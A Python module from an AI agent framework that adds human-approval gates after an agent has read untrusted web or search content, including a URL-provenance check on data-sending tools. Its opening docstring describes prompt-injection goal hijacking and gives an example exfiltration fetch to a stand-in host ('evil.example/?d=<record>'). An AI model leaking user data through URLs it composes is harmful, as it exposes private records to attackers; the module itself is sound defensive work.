"""Stricter approval once an agent has read outside content.

Prompt injection through a fetched page or a search result cannot be fully
prevented, so this limits what a hijacked agent can do (OWASP Agentic 2026,
ASI01 goal hijack). Once a segment has received output from a tool marked
`untrusted_source`, every later side-effecting call parks on approval, even on
a trusted channel where the gate does not apply, unless that attachment
is `allow_autonomous`.

Two pieces:

- `UntrustedContentMiddleware` sets `untrusted_read` in the agent's graph
  state the first time it sees such a result. It is a checkpointed private
  field, so it survives a resume and carries across segments of the same
  conversation, and it is never cleared. It checks before each model call,
  ahead of summarization, so the evidence is seen before it can be compacted
  away.
- `untrusted_gate` is a `HumanInTheLoopMiddleware` whose `when` predicate
  reads that flag, so it parks only after the agent has read outside content.

URL provenance adds the other half: a tainted agent can leak data
without changing anything, by fetching `https://evil.example/?d=<record>`. So an
*egress* tool (`ToolSpec.sends_data_out`) that is not side-effecting also parks
after an untrusted read (and from the start on an untrusted channel), unless
the call is *proven* (`egress_call_proven`): the model did not choose where the
data goes. A call naming no URL goes to the tool's own fixed endpoint (the
search provider, the MCP server) and passes. A call naming a URL passes only
when every string argument is a URL seen verbatim in a message the model did
not write (a tool result, the user's message): following a link is fine, a URL
the model composed is not.

A member's reading taints the lead too. Members run inside the lead's `task`
call with their own short-lived state, so a member that reads outside content
records its delegation in the segment's `UntrustedLedger`, and the lead marks
itself when that delegation's result comes back: what the member returns was
written after reading the content.
"""

from __future__ import annotations

import operator
import re
from collections.abc import Iterator
from typing import Annotated, Any, NotRequired

from langchain.agents.middleware import HumanInTheLoopMiddleware, InterruptOnConfig
from langchain.agents.middleware.types import AgentMiddleware, AgentState, PrivateStateAttr
from langchain_core.messages import AIMessage, ToolMessage
from langgraph.runtime import Runtime
from tamtree_plugin_sdk.tools import ToolSpec

from tamtree_ai.crew.events import current_delegation

__all__ = [
    "EGRESS_APPROVAL_REASON",
    "UNTRUSTED_APPROVAL_REASON",
    "UntrustedContentMiddleware",
    "UntrustedLedger",
    "egress_call_proven",
    "egress_gate",
    "untrusted_gate",
]

UNTRUSTED_APPROVAL_REASON = "This agent read content from the web earlier in this run."
EGRESS_APPROVAL_REASON = (
    "This run's input came from outside the workspace, and this call sends data to an"
    " address the agent chose."
)

#: An absolute http(s) URL inside free text, stopping at whitespace, quotes and
#: brackets; trailing sentence punctuation is trimmed by `_urls`.
_URL = re.compile(r"https?://[^\s\"'<>()\[\]{}`]+", re.IGNORECASE)
_TRAILING = ".,;:!?"

#: The lead's delegation tool (deepagents' `SubAgentMiddleware`).
_TASK_TOOL = "task"


class UntrustedState(AgentState[Any]):
    # OR-reduced: in step mode each parallel `task` resume whose member read
    # outside content writes it in the same superstep, and a plain key takes
    # one write per step (`InvalidUpdateError`, hosted 2026-11-09). The reducer
    # must be the last metadata item for LangGraph to find it.
    untrusted_read: NotRequired[Annotated[bool, PrivateStateAttr, operator.or_]]


class UntrustedLedger:
    """The delegations, by the lead's `task` tool call id, whose member read
    outside content. One per segment, shared by the lead and every member."""

    def __init__(self) -> None:
        self.delegations: set[str] = set()


class UntrustedContentMiddleware(AgentMiddleware[UntrustedState, Any, Any]):
    """Sets `untrusted_read` once this agent has read outside content."""

    state_schema = UntrustedState

    def __init__(self, *, untrusted_tools: set[str], ledger: UntrustedLedger) -> None:
        super().__init__()
        self._untrusted = frozenset(untrusted_tools)
        self._ledger = ledger

    def _read(self, message: object) -> bool:
        if not isinstance(message, ToolMessage) or message.status == "error":
            return False
        if message.name in self._untrusted:
            return True
        return message.name == _TASK_TOOL and message.tool_call_id in self._ledger.delegations

    def before_model(self, state: UntrustedState, runtime: Runtime[Any]) -> dict[str, Any] | None:
        tainted = bool(state.get("untrusted_read")) or any(
            self._read(message) for message in state.get("messages", [])
        )
        if not tainted:
            return None
        # Inside a member: tell the lead, whose `task` result this becomes.
        delegation = current_delegation()
        if delegation is not None:
            self._ledger.delegations.add(delegation.delegation_id)
        return None if state.get("untrusted_read") else {"untrusted_read": True}

    async def abefore_model(
        self, state: UntrustedState, runtime: Runtime[Any]
    ) -> dict[str, Any] | None:
        return self.before_model(state, runtime)


def _after_untrusted_read(request: Any) -> bool:
    return bool(request.state.get("untrusted_read"))


def _strings(value: Any) -> Iterator[str]:
    """Every string leaf of a tool call's arguments."""
    if isinstance(value, str):
        yield value
    elif isinstance(value, dict):
        for item in value.values():
            yield from _strings(item)
    elif isinstance(value, list | tuple):
        for item in value:
            yield from _strings(item)


def _urls(text: str) -> set[str]:
    return {match.rstrip(_TRAILING) for match in _URL.findall(text)}


def _text(content: Any) -> str:
    """A message's content as text: a string, or the text parts of a list."""
    if isinstance(content, str):
        return content
    if isinstance(content, list):
        return " ".join(
            part if isinstance(part, str) else str(part.get("text", ""))
            for part in content
            if isinstance(part, str | dict)
        )
    return ""


def _seen_urls(messages: list[Any]) -> set[str]:
    """URLs in every message the model did not write: tool results, the
    user's and the system's. Its own messages (and tool-call arguments) are
    exactly what provenance must not count."""
    seen: set[str] = set()
    for message in messages:
        if not isinstance(message, AIMessage):
            seen |= _urls(_text(getattr(message, "content", "")))
    return seen


def egress_call_proven(tool_call: dict[str, Any], messages: list[Any]) -> bool:
    """URL provenance: True when this egress call cannot send data to a
    destination the model chose. No URL in the arguments: the tool's own fixed
    endpoint, proven. Otherwise every string argument must be a URL seen
    verbatim in `messages` outside the model's own output; any other text
    beside a URL could be the payload, so it is not proven."""
    strings = list(_strings(tool_call.get("args", {})))
    if not any(_urls(text) for text in strings):
        return True
    seen = _seen_urls(messages)
    return all(text in seen for text in strings)


def _egress_unproven(request: Any) -> bool:
    return not egress_call_proven(request.tool_call, request.state.get("messages", []))


def _after_untrusted_read_and_unproven(request: Any) -> bool:
    return _after_untrusted_read(request) and _egress_unproven(request)


def _egress_only(specs: list[ToolSpec]) -> list[ToolSpec]:
    """The egress-only tools: they send data out but change nothing (a
    side-effecting one is gated by the existing gates already)."""
    return [
        spec
        for spec in specs
        if spec.sends_data_out() and not spec.side_effecting and not spec.allow_autonomous
    ]


def egress_gate(specs: list[ToolSpec]) -> HumanInTheLoopMiddleware | None:
    """On an untrusted channel: the run is tainted from its first message
    (someone else's text), so an unproven egress call parks from the start.
    Side-effecting tools are the gate's; this covers the rest."""
    gated: dict[str, bool | InterruptOnConfig] = {
        spec.id: InterruptOnConfig(
            allowed_decisions=["approve", "edit", "reject", "respond"],
            description=f"{EGRESS_APPROVAL_REASON} Approve running {spec.id}?",
            when=_egress_unproven,
        )
        for spec in _egress_only(specs)
    }
    return HumanInTheLoopMiddleware(interrupt_on=gated) if gated else None


def untrusted_gate(specs: list[ToolSpec]) -> HumanInTheLoopMiddleware | None:
    """The approval gate after an untrusted read: side-effecting calls (the
    same tools the gate covers; `allow_autonomous` opts one out) and, from
    Unproven egress calls, parked only once `untrusted_read` is set. None
    when nothing could be gated."""
    gated: dict[str, bool | InterruptOnConfig] = {
        spec.id: InterruptOnConfig(
            allowed_decisions=["approve", "edit", "reject", "respond"],
            description=f"{UNTRUSTED_APPROVAL_REASON} Approve running {spec.id}?",
            when=_after_untrusted_read,
        )
        for spec in specs
        if spec.side_effecting and not spec.allow_autonomous
    }
    # A tool that only sends data out parks too, unless the call is
    # proven (see `egress_call_proven`).
    gated |= {
        spec.id: InterruptOnConfig(
            allowed_decisions=["approve", "edit", "reject", "respond"],
            description=f"{UNTRUSTED_APPROVAL_REASON} Approve running {spec.id}?",
            when=_after_untrusted_read_and_unproven,
        )
        for spec in _egress_only(specs)
    }
    return HumanInTheLoopMiddleware(interrupt_on=gated) if gated else None
